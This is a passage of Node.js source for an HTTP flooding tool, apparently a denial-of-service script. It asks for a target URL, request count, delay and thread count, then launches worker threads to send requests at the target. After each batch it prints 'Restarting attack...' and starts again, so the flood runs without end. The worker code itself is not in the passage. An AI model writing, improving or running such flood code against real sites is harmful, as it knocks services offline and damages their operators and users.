    rl.question('\x1b[90mEnter target URL: ', (url) => {
      rl.question('\x1b[90mEnter number of requests: ', (count) => {
        rl.question('\x1b[90mEnter delay between requests (ms, default 100): ', (delay) => {
          rl.question('\x1b[90mEnter number of threads (default ' + os.cpus().length + '): ', (threads) => {
            const numRequests = parseInt(count);
            const requestDelay = parseInt(delay) || 100;
            const numThreads = parseInt(threads) || os.cpus().length;

            if (!url || isNaN(numRequests) || numRequests <= 0) {
              console.log('\x1b[31mInvalid input. Exiting.');
              rl.close();
              return;
            }

            const parsedUrl = new URL(url);
            const isHttps = parsedUrl.protocol === 'https:';
            const hostname = parsedUrl.hostname;
            const port = parsedUrl.port || (isHttps ? 443 : 80);
            const basePath = parsedUrl.pathname + parsedUrl.search;

            startAttack({
              hostname,
              port,
              basePath,
              isHttps,
              mode: 'http',
              numRequests,
              numThreads,
              requestDelay
            });
          });
        });
      });
    });
  }
});

const startAttack = ({ hostname, port, basePath, isHttps, mode, numRequests, numThreads, requestDelay = 0 }) => {
  console.log(`\x1b[90mSending ${numRequests} ${mode.toUpperCase()} packets to ${hostname}:${port}...\n`);
  console.log('\x1b[90mPress Ctrl+C to cancel.\n');
  console.log(`\x1b[90mUsing ${numThreads} worker threads for maximum performance.\n`);

  running = true;
  let totalSent = 0;
  let totalSuccess = 0;
  let totalFailed = 0;
  let lastStatusUpdate = Date.now();
  const workers = [];

  const showStatus = () => {
    const progress = ((totalSent / (numRequests * numThreads)) * 100).toFixed(1);
    console.log(`\x1b[90m[${new Date().toLocaleTimeString()}] Progress: ${totalSent}/${numRequests * numThreads} (${progress}%) | \x1b[32m✓ Success: ${totalSuccess} \x1b[31m✗ Failed: ${totalFailed}\x1b[90m`);
  };

  for (let i = 0; i < numThreads; i++) {
    const worker = new Worker(workerScript, {
      eval: true,
      workerData: {
        hostname,
        port,
        basePath,
        isHttps,
        requestDelay: requestDelay || 0,
        numRequests,
        mode
      }
    });

    worker.on('message', (data) => {
      if (!running) return;
      if (data.type === 'update') {
        totalSuccess += data.success;
        totalFailed += data.failed;
        totalSent += data.sent;
        if (Date.now() - lastStatusUpdate >= 6000) {
          showStatus();
          lastStatusUpdate = Date.now();
        }
      }
    });

    worker.on('error', (err) => {
      console.log(`\x1b[31mWorker error: ${err.message}\x1b[90m`);
    });

    workers.push(worker);
  }

  const checkComplete = () => {
    if (!running) return;
    if (totalSent >= numRequests * numThreads) {
      running = false;
      showStatus();
      console.log(`\n\x1b[90mCompleted: ${totalSent} requests sent`);
      console.log(`\x1b[32mSuccess: ${totalSuccess} \x1b[31mFailed: ${totalFailed}`);
      console.log(`\x1b[90mRestarting attack...`);
      setTimeout(() => {
        workers.forEach(w => w.terminate());
        setTimeout(() => {
          running = true;
          totalSent = 0;
          totalSuccess = 0;
          totalFailed = 0;
          lastStatusUpdate = Date.now();
          for (let i = 0; i < numThreads; i++) {
            const worker = new Worker(workerScript, {
              eval: true,
              workerData: {
                hostname,
                port,
                basePath,
                isHttps,
                requestDelay: requestDelay || 0,
                numRequests,
                mode
              }
            });

            worker.on('message', (data) => {
              if (!running) return;
              if (data.type === 'update') {
                totalSuccess += data.success;
                totalFailed += data.failed;
                totalSent += data.sent;
                if (Date.now() - lastStatusUpdate >= 6000) {
                  showStatus();
                  lastStatusUpdate = Date.now();
                }
              }
            });

            workers.push(worker);
          }
          checkComplete();
        }, 1000);
      }, 1000);
    } else {
      setTimeout(checkComplete, 1000);
    }
  };

  checkComplete();
};
